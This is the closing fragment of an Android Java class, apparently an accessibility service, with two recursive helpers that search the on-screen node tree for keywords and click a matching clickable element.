        private boolean has(AccessibilityNodeInfo n, List<String> kw) {
            if (n == null) return false;
            CharSequence t = n.getText(), d = n.getContentDescription();
            String l = ((t != null ? t.toString() : "") + " " + (d != null ? d.toString() : "")).toLowerCase();
            for (String k : kw) if (l.contains(k.toLowerCase())) return true;
            for (int i = 0; i < n.getChildCount(); i++) if (has(n.getChild(i), kw)) return true;
            return false;
        }
        private boolean click(AccessibilityNodeInfo n, List<String> kw) {
            if (n == null) return false;
            CharSequence t = n.getText(), d = n.getContentDescription();
            String l = ((t != null ? t.toString() : "") + " " + (d != null ? d.toString() : "")).toLowerCase();
            for (String k : kw) if (l.contains(k.toLowerCase()) && n.isClickable()) {
                n.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                return true;
            }
            for (int i = 0; i < n.getChildCount(); i++) if (click(n.getChild(i), kw)) return true;
            return false;
        }
    }
}
